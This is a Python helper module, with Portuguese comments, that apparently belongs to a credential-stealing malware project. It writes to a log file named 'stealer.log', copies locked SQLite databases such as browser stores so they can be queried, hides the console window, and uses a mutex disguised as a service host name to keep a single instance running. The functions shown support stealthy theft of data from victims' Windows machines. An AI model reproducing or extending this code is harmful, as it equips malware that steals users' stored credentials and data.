import ctypes
import os
import shutil
import sqlite3
import tempfile
import threading
from datetime import datetime, timezone

SINKS = []


def add_sink(fn) -> None:
    """Registra um consumidor de log (usado pelo painel)."""
    SINKS.append(fn)


def log(msg: str) -> None:
    line = f"[{datetime.now(timezone.utc):%H:%M:%S}] {msg}"
    try:
        print(line)
    except Exception:
        pass
    for sink in SINKS:
        try:
            sink(line)
        except Exception:
            pass
    try:
        with open(os.path.join(tempfile.gettempdir(), "stealer.log"), "a", encoding="utf-8") as f:
            f.write(line + "\n")
    except Exception:
        pass


def safe(fn, *args, **kwargs):
    """Executa fn e nunca levanta exceção."""
    try:
        return fn(*args, **kwargs)
    except Exception as e:
        log(f"! {getattr(fn, '__name__', fn)}: {e}")
        return None


def run_parallel(tasks, timeout=90):
    threads = [threading.Thread(target=t, daemon=True) for t in tasks]
    for t in threads:
        t.start()
    for t in threads:
        t.join(timeout)


def human_size(n: int) -> str:
    for unit in ("B", "KB", "MB", "GB"):
        if n < 1024:
            return f"{n:.1f}{unit}"
        n /= 1024
    return f"{n:.1f}TB"


def copy_locked(src: str, dst: str) -> str:
    """Copia arquivo possivelmente travado (SQLite em uso)."""
    os.makedirs(os.path.dirname(dst), exist_ok=True)
    try:
        shutil.copy2(src, dst)
    except (PermissionError, OSError):
        with open(src, "rb") as fi, open(dst, "wb") as fo:
            shutil.copyfileobj(fi, fo, 1024 * 256)
    return dst


def dump_sqlite(path: str, query: str, params=()):
    """Roda query em cópia temporária do banco e devolve as linhas."""
    tmp = os.path.join(tempfile.gettempdir(), f"{os.getpid()}_{abs(hash(path))}.db")
    copy_locked(path, tmp)
    try:
        con = sqlite3.connect(f"file:{tmp}?mode=ro", uri=True)
        try:
            return con.execute(query, params).fetchall()
        finally:
            con.close()
    finally:
        safe(os.remove, tmp)


def hide_console() -> None:
    try:
        hwnd = ctypes.windll.kernel32.GetConsoleWindow()
        if hwnd:
            ctypes.windll.user32.ShowWindow(hwnd, 0)
    except Exception:
        pass


def single_instance(name: str = "Global\\svc_host_9f3") -> bool:
    """True se já existe outra instância rodando."""
    try:
        h = ctypes.windll.kernel32.CreateMutexW(None, False, name)
        return ctypes.windll.kernel32.GetLastError() == 183 and h
    except Exception:
        return False